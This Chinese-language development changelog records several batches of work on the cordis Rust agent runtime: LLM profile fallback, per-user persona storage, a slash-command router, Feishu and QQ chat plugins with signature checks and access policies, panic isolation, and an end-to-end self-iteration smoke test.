- [x] **host.rs LLM 网络链路 darwin 覆盖**（`tests/host_llm_coverage.rs` 新建 + `tests/runtime_host.rs` 去 linux 守卫）— `agent_send`（成功 + auto_save、session-not-found）、`agent_send_with_fallback`（无 fallback 指针直通、default 失败降级到 fast 并记 `/llm-profile` InvokeFailure issue、乐观探测恢复切回、双 profile 全挂返回 primary error 且恢复 desired）、`swap_session_profile`、`set_degraded`、`send_chat_request` 内 3 次重试（503 两次后 200）全部在 darwin 实跑。做法：`host_llm_coverage.rs` 用**空 artifact index 的最小 fixtures** 跨平台秒级 boot（不碰 dylib），LLM 端点指向 chunked mock SSE server；`runtime_host.rs` 的 3 个 agent 驱动 `iterate_plugins` 测试去掉 `linux_dylib_artifacts_available()` 守卫（`ensure_fixture_artifacts` 会为本机 target 重建 fixture dylib），覆盖 `PluginIterationAgentBackend::execute_tool` 各分支（scaffold_child_plugin / replace_file(s)_exact / run_plugin_test / record_iteration_summary / 警告重试）。mock server 用确定性脚本化 503/200 序列，避免 reserve-then-drop 端口复用竞态。

### 5.2.32 Soul / LLM Profile / 指令路由 / 消息可靠性（J-P 批，2026-07-21）

多用户化 + 无 LLM 韧性一期，五项能力，全部遵循 kernel=槽+默认实现、plugin=覆写的边界：

**J批 — envelope 身份字段**：`AgentEnvelope` 新增 `sender_id`（如 `feishu:ou_x`）/ `conversation_kind`（private|group），全部 `serde(default)` 向后兼容；`soul_key = {sender_id}#{conversation_kind}`（无身份回落 session_key）。feishu 填充身份；**qq 从纯文本 trigger 升级为完整 envelope**（获得回复路由能力），`qq_send` 的 `reply_to` 接受 i64/字符串双类型。

**K批 — LLM profile 表**（config.rs）：`llm_api.yaml` 支持 `profiles: {name: {...}}` 具名表（`LlmProfile` = flatten 的 `LlmApiConfig` + `fallback` 指针）；旧单份格式自动包装为 default；`LlmProfileRegistry::resolve` 未知名回落 default、缺 default 自动补齐、自指/悬空 fallback 无效化。`agent_start_with(AgentStartOptions{profile, soul_key})` 按名选配置。凭据仍走 env/config，绝不进任何 per-user 存储。

**L批 — profile 自动 fallback**（host.rs `agent_send_with_fallback`）：请求打穿（send_chat_request 内 3 次重试耗尽）→ 机械切 `fallback` profile 重试一次；降级期间每次 send 先乐观探测原 profile，成功即切回。每次切换/恢复记 kernel issue（`/llm-profile`）+ notify 用户可见通知，**绝不静默换模型**。`AgentSession::swap_config` 换端点保留历史。

**M批 — 消息可靠性**（main.rs `mod pending`）：LLM+fallback 全挂时消息落盘 `data/pending/{key}.json`（合并式 spill，原子写），同 session 下条消息到来时前置重放，成功后清除；渠道立即收到固定模板回执（不经 LLM）。用户体验从"消息被吞"变为"回复迟到"。

**N批 — 指令路由器**（`command_router.rs`）：`/` 前缀消息在 inbox 拦截，**完全不经 LLM**，经 envelope 现有回复通路直接回。内建 `/status` `/help` `/reset` `/soul`；插件经 docs `command_name` + 约定节点 `command_entry` 注册指令；未知指令回提示。这同时是 LLM 全挂时的管理面（/status 在模型宕机时照常工作）。权限一期 = 渠道 policy；/reset、/soul 只作用于调用者自己的会话/soul。feishu/qq 的 `should_process` 从丢弃 `/` 改为放行。

**O批 — Soul 槽**（`soul.rs`）：`Soul{persona, profile, updated_at_ms, updated_by}` + `SoulProvider` trait + kernel 内建 `FileSoulProvider`（`data/souls/{key}.json`，0600/0700，无插件无 DB 也可用）。system prompt 三段化：base + soul overlay + plugin hints。插件覆写走**约定能力节点**：加载中的插件同时声明 `soul_get`+`soul_set` 节点即接管存取（每次取用时解析，reload 自动生效）。写路径 = agent 工具 `set_soul`（merge 语义；**不暴露 soul_key 参数**，host 绑定当前 session，杜绝越权改他人人格；profile 名校验白名单）。soul.profile 引用在 inbox 建会话时决定 LLM profile；变更只影响新会话（/reset 后生效）。`AgentSessionSnapshot` 新增 `soul_key`（serde default 兼容旧快照）。**（后续修正）** 本批的 session `soul_key` 建会话时冻结在群聊里会导致 persona 错位，5.2.34 H1 改为 persona 随最近发言者刷新（profile 仍保持 session 起点）。

**P批 — soul_store 插件**（`fixtures/plugins/soul_store/`）：rusqlite（bundled）SQLite 存储，`data/souls.db`，`soul_get`/`soul_set` 两节点验证覆写路径端到端；不加载时回落文件。

**验证**：envelope 3 单测 + profile 4 单测 + pending 2 单测 + soul 3 单测 + router 1 单测 + soul_store 3 单测 + qq/feishu 更新单测；集成测试 `llm_profile_fallback_degrades_and_recovers`（双 mock server 降级/恢复 + issue 断言）、`soul_roundtrip_profile_reference_and_scope_guard`、`soul_store_plugin_overrides_file_provider`。

**待办（二期候选）**：
- 指令 admin 白名单层（当前 = 渠道 policy）。
- fallback 探测冷却（当前每次 send 都探测，降级期吞吐减半）。
- 用户自助 soul 编辑指令（当前走 agent 工具，涉及提示词注入面需单独评估）。
- ~~pending spill 的容量上限与过期清理~~ → 5.2.40 已闭合（7 天 TTL + `data/pending.archive/` 归档，仍无容量上限）。

### 5.2.31 飞书 WSS 长连接 + openclaw 风格策略面 + 卡片两段式（I 批，2026-07-21）

H 批的 feishu 插件源码曾因 sshfs 静默丢失事故从 checkout 消失（仅剩 `.so`），本批先从 `save_draft_and_revert` 保留的 `.cordis-drafts/untracked-*` 快照恢复源码并**提交进 git**（`51f5951`），再做三项扩展（接口面参考 openclaw 的飞书通道）：

**WSS 长连接模式（`fixtures/plugins/feishu/src/ws.rs`，默认）**：
- `feishu_serve` payload 新增 `mode: "ws" | "webhook"`（默认 ws）。ws 模式无需公网回调 URL / verification_token / encrypt_key：`POST /callback/ws/endpoint`（AppID/AppSecret）换取一次性 wss URL，事件经 protobuf `Frame`（proto2，手写 varint 编解码，不引入 prost）到达，帧内 ACK（`{"code":200}` 写回原帧回发）。
- 心跳 ping/pong（服务端可经 pong payload 下发 ClientConfig 动态调参）、sum/seq 分片合包（5s 窗口）、断线重连（抖动 + 重 bootstrap，403 凭证错误退避 10min）。凭证未配置时挂起等待 `feishu_entry` configure。
- webhook 模式完整保留（本地测试 / 有公网场景）。协议参考 larksuite/oapi-sdk-go v3 `ws/` 模块。依赖新增 `tungstenite`（rustls）。

**openclaw 风格访问控制**（配置项与 openclaw 飞书通道对齐）：
- `dm_policy: open|allowlist|pairing`（默认 pairing：未知用户私聊收到 6 位确定性配对码，管理员经 `feishu_entry action=approve_pairing` 批准后写入 `dm_allow_from` 持久化；`list_pending` 列待批）。
- `group_policy: open|allowlist|disabled`（默认 allowlist）+ `group_allow_from`；`require_mention` 缺省派生：group_policy=open 时不要求 @，否则要求。
- 原 parse 阶段的 @ 门控拆为 `parse_message_event`（纯结构解析，记录 `mentioned`）+ `policy_gate`（策略判定），webhook/ws 双模共用 `process_outcome`。

**卡片两段式回复**（token 级流式的近似，见待办）：
- 收到消息受理后立即发"⏳ 思考中…" interactive 卡片（`card_replies` 配置可关，默认开），message_id 记入 pending map（key=reply_target）。
- agent 回复经 envelope 回调 `feishu_send` 时，若该 target 有 pending 卡片则 `PATCH /open-apis/im/v1/messages/{id}` 更新为 markdown 终稿卡片；PATCH 失败回退发新消息（回复永不丢失）。`update_message_id` payload 可显式指定更新目标。

**验证**：feishu 26 单测（原 11 + Frame roundtrip/varint/合包/service_id 解析/未知字段跳过 + 策略矩阵 8 项 + pairing 流程 + 卡片形状）+ scaffold 全绿；clippy 零实质 warning；runtime lib 89 / architecture 17 回归全绿。`startup_invoke.json` feishu 条目改为 `mode:"ws"`。

**待办**：
- 真机部署：飞书开发者后台建自建应用（事件订阅选"长连接"、订阅 `im.message.receive_v1`、开 `im:message` 权限族），`feishu_entry` configure 写入 app_id/app_secret/bot_open_id。
- token 级流式卡片（openclaw `streaming: partial`）需要 kernel `agent_send` 暴露 chunk 回调，涉及 agent.rs 流式读取层外露，另立批次。

### 5.2.30 消息路由解耦 + 飞书插件（H 批，2026-07-21）

在飞书上真机部署插件的需求,暴露出 runtime `main.rs` inbox loop 硬编码了 QQ 专属逻辑,违反 Kernel/Plugin 边界。本批做了**解耦 + 新插件**两件事。

**消息路由解耦(核心)**:
- 原 inbox loop 用 `strip_prefix("[QQ group from ")` 从裸 prompt 解析 group_id 分 session,`respond` 时写死 `host.invoke("qq","qq_send",{target:"group:{gid}"})`。runtime 认识 "qq"/"qq_send",协议耦合。
- 改为**结构化 envelope 路由**:`agent_trigger` 传 JSON envelope(`source_plugin`/`reply_node`/`session_key`/`display`/`reply_target`/`reply_to`)。runtime 新增 `AgentEnvelope`(`main.rs`),按 `session_key` 分 session、`respond` 时 `host.invoke(env.source_plugin, env.reply_node, ...)` 动态回调来源插件。解析容错:非 envelope 的裸字符串回退为 display+session_key(兼容未迁移调用者)。
- **qq 迁移**:poller 从拼前缀字符串改为构造 envelope(`source_plugin:"qq"`/`session_key:"qq:group:{id}"`/`reply_target:"group:{id}"`)。`NodeRequest.reply_to` 加 `de_opt_i64_flexible`(runtime 透传的是字符串,直接调用者可能传 int,两者都接)。旧契约测试 `agent_prompt_format_is_parseable` 改为 `agent_envelope_carries_routing_fields`。qq E2E 5/5 全绿,迁移无回归。

**飞书插件**(`fixtures/plugins/feishu/`,与 qq 同构):
- `feishu_serve`(Task,:8100,`POST /feishu/event`)、`feishu_send`(text/card/reply)、`feishu_entry`(configure/status)。
- 飞书特有:url_verification challenge 握手 + `verification_token` 校验 + 可选 AES-256-CBC 解密(key=SHA256(encrypt_key),IV=密文前16字节);event schema 2.0(`im.message.receive_v1`);群聊 @机器人门控(`mentions` 含 bot open_id 才处理,单聊无条件);出站用 `tenant_access_token`(带 60s 提前刷新的缓存)POST `open.feishu.cn/open-apis/im/v1/messages`;引用回复走 `/messages/{id}/reply`;卡片按钮 `card.action.trigger` 回调转为合成消息。
- 11 单测(challenge/token/AES 往返/@门控/target/envelope/卡片)全绿。`ureq` 开 `tls` feature(qq 只发本地 http 没开)。

**验证**:build/build --tests 零 warning;feishu 11 + qq 10 单测;runtime lib 89 + architecture 17 + crash_recovery 6 + semantics 15 + auto_update 5 + shell_plugin 8 全绿;qq E2E 5/5;本地 serve + curl 端到端:challenge 应答、群@消息、单聊消息三条链路全通,两条消息(群 oc_final / 单聊 oc_p2p)各自分 session、agent 回复经 envelope 正确回调 `feishu_send`,证明解耦生效(runtime 不认识具体协议)。

**待办**:真机部署等用户在飞书开发者后台建自建应用取凭证(App ID/Secret/Verification Token/可选 Encrypt Key),经 `feishu_entry` configure 写入,公网回调 `https://<域名>/feishu/event`。

**过程教训**:MomoiAiri 的 sshfs 挂载写入不可靠——经挂载用工具新建的文件会静默丢失(编译期短暂可见但未 writeback)。改用 ssh heredoc / base64 直写 + grep 确认。

### 5.2.29 QQ 链路移交的三个 runtime 问题（G 批，2026-07-20）

D 批（QQ 对话链路 E2E 验证，5.2.25）记录、移交给 runtime 的三个问题，全部修完：

1. **`CORDIS_CONFIG_DIR` 显式覆盖**（[config.rs `discover_config_dir`](../../crates/cordis-runtime/src/config.rs)）：原逻辑靠 `fixtures_root.parent()/config` 的兄弟目录启发式定位 `llm_api.yaml`，但 fixtures 被拷到临时目录（测试、`config/` 被 gitignore 的 git worktree）时失效。新增环境变量优先级最高，空值忽略。已验证 `CORDIS_CONFIG_DIR=/tmp/altconfig` 下 invoke 正常。
2. **inbox 背压**（[main.rs `AGENT_TRIGGER_TX`](../../crates/cordis-cli/src/main.rs)）：inbox 消费者阻塞在 LLM 往返上，原 unbounded `mpsc::channel` 在 DeepSeek 慢于消息速率时无限增长。改为 `sync_channel(256)` 有界通道；溢出时 `try_send` 失败，丢**最新**消息并计数（qq 插件上游已去重+批处理，持续过载下有界丢失优于无限内存增长）；前 5 次 + 之后每 50 次打一条 stderr。
3. **`_cordis_agent_trigger` 调试残留移除**（[main.rs](../../crates/cordis-cli/src/main.rs)）：每次 trigger 都 `fs::write("/tmp/trigger_called.txt", ...)`，多实例互相覆盖、生产环境无意义。直接删除。

`cargo build` + lib 89 测试全绿；runtime-only serve 冒烟正常。

### 5.2.28 runtime_host.rs 三类存量失效全部闭合（F 批，2026-07-20）

5.2.27 记录的三类债务 + 排查中暴露的四个连带问题，全部修完。`cargo test --test runtime_host` **25/25 全绿**（此前 17/25）。

**测试侧修复**：
1. **modulo → dist（`~` 绝对差算子）**：三个脚本化 agent 测试原剧本是"给 expr 加 `%`"，但 fixture 在 `2eb0ff4`（2026-06-02）已实现 modulo，`replace_once` 锚点断言"内容未变"必炸。剧本换成 fixture 没有的 `~` (dist) 算子，同样走 scaffold 子插件 + lexer/parser/evaluator 三层接线 + promote/retry 流程，测试语义完整保留。
2. **serve_mode 去掉 `--runtime-only`**：该 flag 语义已在 QQ 集成（`5f4ad00`）变为 inbox 驻留模式、不再消费 stdin REPL 命令。两测试改走普通 serve 模式 + `setup_fixture_workspace_copy`（prepare_artifacts 需要能解析 SDK path 依赖）；candidate 控制面测试的 demo process 插件换成真实 expr dylib（手工拼的 index 条目会被 prepare 重建抹掉 `execution` 字段）。
3. **LoadTimeout flake**：`default_loader_config` 的 `load_timeout_ms` 30s → 120s（单跑 1-16s，25 测试并行时 CPU 饥饿常态超 30s；120s 仍能兜住真死锁）。四个重型脚本化测试加 `#[serial]`。
4. **docs_drift 测试语义修正**：P0-14/P2-34 之后 dylib 内嵌 docs 是 ground truth，篡改 index.json 缓存不再产生 "docs_changed" 快照 diff，而是被 loader 反向 auto-heal。断言改为验证 heal（live snapshot 保持原 summary + index.json 被治愈）。

**排查中发现并修复的 runtime 真 bug（三个）**：
1. **boot 恢复后快照未刷新**（[host.rs:1167-1199](../../crates/cordis-runtime/src/host.rs#L1167)）：boot 时 journal replay 发生在初始快照构建**之后**，恢复了源码和 artifact 但 live registry 仍是崩溃前候选的 docs/nodes。修复：replay 返回 `true` 时补一次 `host.reload("/")`。
2. **scaffold 子插件被 target-only rebuild 丢弃**（[host.rs:2796](../../crates/cordis-runtime/src/host.rs#L2796)）：`45febba` 把 iteration rebuild 从全量收窄到 `-p <target>`，但 scaffold 出的新 crate 既不在 target 的 build graph 也不在 index.json，导致"agent 新增子插件"的 promote 永远失败（`missing plugin scaffold` / 插件注册不上）。修复：changed_paths 含任何 Cargo.toml（结构性变更）时走全量 `rebuild_fixture_artifacts` 重新解析插件图 + 重建 index。
3. **stage_file 硬链接破坏快照隔离**（[plugin/artifact.rs](../../crates/cordis-runtime/src/plugin/artifact.rs)）：staged snapshot 用 `hard_link` 优化，但硬链接共享 inode——任何对源文件的就地写（`fs::write`）同时改写已冻结的快照副本，"旧快照不可变"保证失守。修复：一律 copy。
4. **scaffold 模板两处腐化**（host.rs 模板函数）：生成的 lib.rs 调 `plugin_docs(5 args)` 而 SDK 已是 6 参（缺 `command_name`），编译必炸；生成的 Cargo.toml 缺 `allow_generated_docs = true`，P1-48 收紧后 scaffold 无 interfaces.json 必被 resolver 拒绝。两处模板同步修正。

**顺带**：`fixtures/plugins/root/` 补齐 tests/docs scaffold（此前只有 Cargo.toml + src，任何全量 prepare 都报 missing scaffold）。

### 5.2.26 architecture.rs 失效测试修复（E 批任务 A，2026-07-20）

D 批修掉 `tests/architecture.rs` 的编译错误后暴露的 11 项运行失败，根因是测试写于 `root/child` 嵌套 fixture 时代（P2-10 已拆除）。全部改造完成，`cargo test --test architecture` 17/17 全绿。处置方式：

- **父子链路 6 项 → 迁移到现存 expr 插件树**（expr → lexer/parser/evaluator）。`load_success_and_grants_enforced` 用 `patch_index` 注入 exports / grants_from_parent 覆盖来验证 grants 链（fixture 本身不带 grants）；`optional_child` / `inject_on_unavailable` 用 sha256 篡改（HashMismatch），`required_child` 用删除 artifact（ArtifactMissing）触发父链 InitFailed 传播。新增共享 helper `patch_child_entry`。
- **一个语义修正**：原 `optional/required_child` 测试断言 AbiMismatch，但 loader 的 fingerprint 判定只在 `ArtifactKind::Json` 分支执行；dylib 的 fingerprint 校验延后到 invoke 时由 plugin-host 做（P0-12）。现存 fixtures 全是 dylib，所以旧断言即使在 root/child 时代能过，也只是因为当时 child 是 Json artifact。改用 dylib 路径上真实存在的失效方式，测试语义反而更贴近生产。
- **图导出 2 项 + expr invoke 1 项 → 修断言目标**：`root/child::child_entry` → `time::time_now`；节点 id `expr_evaluator` → 实际的 `expr_eval`（docs 里从来就是 expr_eval，旧断言从未对过 dylib 实物）。
- **multi_producer 1 项 → 跟进 P1-50 文案**：诊断字符串已从 "multiple producers" 改为 "registered-net multi-producer for input ..."，断言同步。
- **path escape / path mismatch 2 项 → 换目标**：`root` 的 `./child` 声明 → `expr` 的 `./lexer`，并加 `assert_ne!` 防 replace 静默失配。

### 5.2.24 REPL / serve 收尾正确性（E 批任务 C，2026-07-20）

批处理式 `cat cmds | cordis-runtime serve fixtures` 时，`kernel iterate-plugins` 的最终结果 JSON 会被后面排队的 `quit` 打断（5.2.22 E2E 二轮复验里 run log 停在第二次 reload 的 `[snapshot] detected`，`final_verdict` 缺失）。改动仅限 [crates/cordis-cli/src/main.rs](../../crates/cordis-cli/src/main.rs)：

- **根因**：serve 主循环里，每条命令的 stdout flush 只发生在 `handle_serve_command` 内部末尾（`io::stdout().flush()`）与主循环的 `Err` 分支；而 `quit`/`exit` 走 `Ok(false) => return Ok(false)`，在到达那个 flush **之前**就 `break` 出循环。批处理模式下 stdout 连到 pipe（全缓冲，非行缓冲），`iterate-plugins` 那一坨大 JSON 还躺在用户态缓冲区里没落地，`quit` 一 break、`run_serve` 返回、进程退出，缓冲区内容随之丢失 → 输出截断。（并非 stdin 并发消费，也非内部 reload 调 `process::exit`——排查过 `iterate_plugins` 全链路：rebuild 子进程用 `Stdio::null()` 接 stdin，两次 reload 与 promote/rollback 都不碰 `process::exit`。）
- **修法**：把主循环尾部改成"先算 `keep_going`，**无条件 `io::stdout().flush()?`，再决定是否 break**"。这样退出路径（`Ok(false)`）与正常路径、错误路径统一都在读下一条 stdin 前 flush 完；命令处理中途不允许 `process::exit`（现状本就没有）。
- **顺带**：新增 `emit_plugin_iteration_result()`，`kernel iterate-plugins` 与 `kernel plan-apply` 两个入口共用。先打印一行人类可读摘要 `iterate-plugins: final_verdict=... changed_paths=[...] blocked_reason=...`，完整 JSON 仍在其后**最后一行**，`tail -1 | jq` 照旧可解析。

**验证**：
- 快速失败路径（policy-blocked 的 `create_file` 到非法子树路径，`iterate_plugins` 立即返回 `rolled_back`，不触碰 rebuild/DeepSeek）：`printf '<req>\nquit\n' | serve fixtures 2>/dev/null | tail -1 | jq -r .final_verdict` → `rolled_back`，`jq 'keys|length'` → 19（结果结构体全字段齐全，无截断）；摘要行 `grep` 命中。
- 慢路径（manual edit_plan：给 `time` 插件新建一个 trivial 通过测试，走完 rebuild + 两次 reload + verify + canary + promote）跑通一次：`final_verdict=promoted`，last line 10769 bytes 完整 JSON。
- `cargo build -p cordis-runtime` 零新增 warning（bin 仍是既有 3 条：SIGTERM 函数指针 cast、`session_id` unused、闭包 `mut`）；`cargo test -p cordis-runtime --lib` 89 passed / 0 failed。
### 5.2.25 QQ 对话链路端到端验证（E 批任务 D，2026-07-20）

首次对 **QQ 消息进来 → agent 处理 → 回复发出去** 的完整链路做端到端验证（此前只有 P0-23 签名单测，整条链从未拉通跑过）。产品面，runtime 侧只读不改。

**链路图**（token 消耗点已标注）：

```
① OneBot 客户端 / curl
      │  POST /onebot/event  (body + X-Signature: sha1=<hmac-sha1(body, access_token)>)
      ▼
② qq_serve HTTP 事件循环  run_event_loop  (lib.rs:491)
      │  verify_onebot_signature 校验签名 (lib.rs:1038)：配了 token → 必校验，失败 401
      │  先回 200 {"status":"ok"}，再解析事件
      ▼
③ handle_onebot_event  (lib.rs:575)
      │  post_type != "message" → 丢弃
      │  黑名单(block_groups) > 灰度白名单(allow_groups) 过滤
      │  extract_message_info 抽取文本 / reply / CQ code
      │  按 message_id 去重 (RECENT_MESSAGE_IDS, FIFO≤200)
      ▼
④ MESSAGE_QUEUE  (VecDeque, 上限 128；满则计数丢弃 MESSAGE_QUEUE_DROPPED)
      ▼
⑤ start_agent_poller 轮询线程  (lib.rs:839, 每 5s 排空)
      │  should_process 过滤（≤2 字符 / 斜杠命令跳过）
      │  拼 prompt: "[QQ group from <gid> (user <uid>)]: <text>"
      │  cordis_plugin_sdk::agent_trigger(prompt)  → dlsym _cordis_agent_trigger
      ▼
⑥ runtime: _cordis_agent_trigger  (main.rs:46) → AGENT_TRIGGER_TX.send
      ▼
⑦ runtime inbox 循环  (main.rs:309, 仅 --runtime-only 模式)
      │  strip_prefix "[QQ group from " 解析 group_id → by_group 分片（防跨群串台 P1-53）
      │  group_id → session 映射 (agent_start，上限 512，LRU 驱逐)
      │  host.agent_send(sid, combined)   ★消耗 DeepSeek token★
      │  解析 agent 输出 JSON: suspend / respond
      ▼
⑧ 若 respond: host.invoke("qq","qq_send",{target:"group:<gid>",message})  (main.rs:408)
      ▼
⑨ qq_send  (lib.rs:1174) → onebot_send_group_msg → HTTP POST 到 onebot_url/send_group_msg
      ▼
⑩ OneBot 客户端发到 QQ 群
```

**注意**：agent 触发有两条并存路径 —— (a) `start_agent_poller` 主动 `agent_trigger`（上图 ⑤→⑥）；(b) agent 主动 `qq_fetch_messages` 拉取。本次验证走 (a) 主动推送路径。另外 inbox 里 agent 的 system hint 要求 agent 自己调 `qq_send` 后 `suspend`，而 main.rs:399 的 `respond` 分支也会兜底发一次——本次实测 agent 走的是 hint 指定的「自己调 qq_send + suspend」路径，sink 收到的正是 agent 主动发的那条。

**分段验证结果**：

| 段 | 内容 | 验证手段 | 结果 |
|----|------|----------|------|
| ② webhook 接收 | /health 就绪 + 事件 POST 返回 200 | `scripts/qq_e2e_verify.sh` A/B 段 | PASS |
| ② 签名校验 | 合法 sig→200，错误 sig→401，无 sig(配token)→401 | `qq_e2e_verify.sh` B/C/D 段 | PASS |
| ③ 事件解析/CQ | segments + raw_message + CQ code 抽取 | 单测 `extract_message_info_*` | PASS |
| ③ 灰度/黑名单 | 白名单只放行白名单群；黑名单优先 | 单测 `webhook_ingest_dedup_whitelist_blocklist_chain` | PASS |
| ④ 去重/队列 | 相同 message_id 只入队一次 | 单测（同上）+ `qq_e2e_verify.sh` E 段 | PASS |
| ⑤ prompt 格式 | poller 拼的 prompt 能被 inbox 反解出 group_id | 单测 `agent_prompt_format_is_parseable_by_session_router` | PASS |
| ⑤→⑦ trigger→路由 | agent_trigger 到达 inbox 并正确分组 | 探针脚本 serve 日志 `inbox: [123456] batch 1 msgs` | PASS |
| ⑦ agent 处理 | DeepSeek 真实调用，agent 回复 | `scripts/qq_e2e_send_probe.sh`（消耗 token，跑 1 次） | PASS |
| ⑧⑨ qq_send 出口 | 回复动作构造正确并到达 HTTP 出口 | mock sink 落盘 | PASS |

出口段实证（mock OneBot sink 捕获）：发「bot 请只回复两个字：收到」，sink 收到
`{"endpoint":"send_group_msg","params":{"group_id":123456,"message":"收到"},"authorization":"Bearer <token>"}`
—— target/message/token 三者构造正确，`group:123456` 被正确解析为 `send_group_msg` + `group_id`。

**脚本**（`scripts/`，均可重复执行）：
- `mock_onebot_sink.py` — mock OneBot v11 HTTP API，拦 send_group_msg/send_private_msg 落盘。
- `send_onebot_event.sh` — 用 openssl 算 HMAC-SHA1 X-Signature，构造并 POST OneBot v11 群消息事件；支持 `--bad-sig`/`--no-sig`/自定义 message_id，便于断言签名与去重。
- `qq_e2e_verify.sh` — 不消耗 token 的分段编排（A~E 段），起 sink + serve，跑签名/去重段，输出 PASS/FAIL。
- `qq_e2e_send_probe.sh` — 消耗 token 的出口段探针（需 `CONFIRM_TOKEN_SPEND=1`），真实 DeepSeek 触发 → 断言 sink 收到 send_group_msg。

**新增测试**：`fixtures/plugins/qq/src/lib.rs` 内 `chain_tests` 模块 +6（webhook 入队/去重/灰度/黑名单、非消息忽略、prompt 格式契约、segments/CQ 抽取、should_process 过滤）。`cargo test -p qq` 由 5 → 11 全绿。

**移交 runtime 的问题（三项已在 G 批 5.2.29 全部闭合）**：
1. ~~测试隔离依赖 `config/` 同级目录~~ → G 批加 `CORDIS_CONFIG_DIR` 覆盖。
2. ~~agent 触发路径无背压~~ → G 批改 `sync_channel(256)` 有界通道 + 溢出计数。
3. ~~`_cordis_agent_trigger` 副作用写死路径~~ → G 批移除 `/tmp/trigger_called.txt` 写入。

### 5.2.22 sha256 同步 + handle panic 隔离（D 批，2026-07-20）

紧跟 5.2.21 E2E smoke 的两条 finding，一次修完：

- **`rebuild_plugin_workspace` 后同步 `index.json` 里 `entry.sha256`**（[plugin/tooling.rs（现 `cordis-tooling/src/lib.rs`）](../../crates/cordis-tooling/src/lib.rs)）：stage-swap 完 `.so` 后，直接读回新文件 sha256，只更新受本次 rebuild 影响的 entry（避免对未 build 的 entry 也刷新，从而误 unlock 一些"stale 但 required"的检测）。原子写回 `index.json`。这条修复消除了 5.2.21 里 verifier 判 `HashMismatch → rolled_back` 的假失败。
- **插件 `handle` panic 隔离**（[plugin/invoke.rs:230, 350-425](../../crates/cordis-runtime/src/plugin/invoke.rs#L230)、[cordis-plugin-host/src/lib.rs:347-370](../../crates/cordis-plugin-host/src/lib.rs#L347-L370)）：`api.handle` 是普通 `fn`（不是 `extern "C"`），Rust 允许 panic 跨帧 unwind，直接把 runtime 撕成 corrupted 状态。两处调用点都包 `catch_unwind(AssertUnwindSafe(...))`，捕获后转 `RuntimeError::InvalidArgument` / `PluginHostError::PluginInvocationFailed`，plugin_path 一并带出。**Service `start`/`stop`（`extern "C" fn`）不在此覆盖范围**：modern rustc 会在任何 panic 尝试 unwind 过 C ABI 时自动 `abort()`，runtime 侧的 `catch_unwind` 拦不住；后续要做 SDK 侧的服务包装。lib.rs 里 code comment 已注明这条边界。

新增单测：`plugin::invoke::panic_isolation_tests` +2（handle panic 转 Err、正常 handle 透传）。lib 测试 87 → 89，全 pass。

**顺带**：`tests/architecture.rs` 里 `scheduler_is_deterministic_across_runs` 引用了 P2-7 已删除的 `run_deterministic` / `ScheduledNode`，本次一并 stub 掉（保留 test 名 + 一段 comment，避免误再引入）。此前 `tests/architecture.rs` 本身另有 11 项因 `root/child` fixture 早年被拆解（P2-10）而失效，非本批范围，记 5.7 待清理。

**E2E 复验**：注入相同 bug 二次跑 `iterate_plugins` — final JSON 因 REPL `quit` 打断没打完，但落盘验证：源码保留 fix 未 rollback；`index.json` sha256 与 `.so` bytes 一致。安全网从"误触发"变为"正确沉默"，agent 的 fix 得以持久化。

### 5.2.23 SDK 侧 service panic 隔离（E 批任务 B，2026-07-20）

紧接 5.2.22 留下的边界：`ServiceVTable::{start,stop}` 是 `extern "C" fn`（[cordis-plugin-sdk/src/lib.rs:302-304](../../crates/cordis-plugin-sdk/src/lib.rs#L302-L304)），modern rustc 在 panic 试图 unwind 穿越 C ABI 帧时自动 `abort()`，runtime 侧（[plugin/invoke.rs:270-273](../../crates/cordis-runtime/src/plugin/invoke.rs#L270-L273) 的 `(vtable.start)(vtable.data)`）的 `catch_unwind` 拦不住（实测 SIGABRT）。隔离必须做在插件侧、在 Rust 帧上、在跨 ABI **之前**。

- **`guard_service_call(op, data, body)`**（SDK）：把用户的 `fn(*mut c_void) -> i32` 服务体包进 `catch_unwind(AssertUnwindSafe(...))`。捕获 panic 后 `eprintln!` 带 `op`（start/stop）与 panic message，返回 `-1`；正常路径透传用户返回码。unwind 在到达任何 `extern "C"` 帧之前就被吃掉，进程不 abort。
- **`service_vtable!{ data=, start=, stop= }` 宏**（SDK，`#[macro_export]`）：生成两个 `extern "C" fn` shim，各自 body 只调 `guard_service_call`，再组装成 `ServiceVTable`。插件只写会 panic 的安全 Rust `fn`，宏保证 catch 在 ABI 内侧。这是 5.2.22 里 "后续要做的 SDK 侧服务包装" 的落地。

**插件迁移情况**：现存唯一真实 service `qq_serve` 目前**不经过** `ServiceVTable` 路径——它跑在普通 `handle` fn 分支（已由 D 批 5.2.22 的 runtime 侧 `catch_unwind` 覆盖，因为 `handle` 是普通 `fn`）。`_cordis_create_service` / `ServiceVTable` 是前瞻性路径，当前无任何插件导出它。因此本任务只落地 SDK 包装层，无需迁移插件；未来任何真正用 `ServiceVTable` 的插件都应通过 `service_vtable!` 构造，天然获得隔离。

**新增单测**（SDK crate，`service_panic_isolation_tests` +3，SDK lib 测试 3 → 6 全 pass）：
- `guarded_panicking_start_returns_minus_one_without_abort` — 直接调 `guard_service_call`，panicky start 返回 -1，进程不 abort。
- `service_vtable_macro_isolates_start_panic` — 用公开宏建 vtable，按 runtime 的方式 `(vtable.start)(vtable.data)` / `(vtable.stop)(vtable.data)` 调用，两者都返回 -1（证明 catch 在 `extern "C"` shim 内侧生效）。
- `service_vtable_macro_passes_through_success_code` — 正常 start/stop 透传返回码（0），不误伤。

**验证**：`cargo test -p cordis-plugin-sdk` 6 pass；`cargo build` 通过（SDK crate 零 warning；main.rs 的 3 条 warning 为既有、非本改动）；`cargo test -p cordis-runtime --lib` 89 pass（fresh worktree 需先补 `fixtures/artifacts/`，该目录为 build 产物非 git-tracked，与本改动无关）。

### 5.2.21 自迭代端到端 smoke test（C 批，2026-07-20）

用真实 DeepSeek LLM + serve REPL 端到端跑一次 `iterate_plugins`，验证从 bug 注入 → 测试失败 → 自动定位 → 编辑 → 编译 → 测试 → rollback 判定的整条链路：

1. **注入 bug**：`fixtures/plugins/time/src/lib.rs` `handle_time_now` 里 `let timestamp = 0i64;`（原本 `dur.as_secs() as i64`）。
2. **注入 sentinel**：`fixtures/plugins/time/tests/sanity.rs` 断言 `timestamp > 0` 且距参考时钟 ±1d。手动 `cargo test --test sanity` 立即失败：`time_now timestamp must be positive, got 0`。
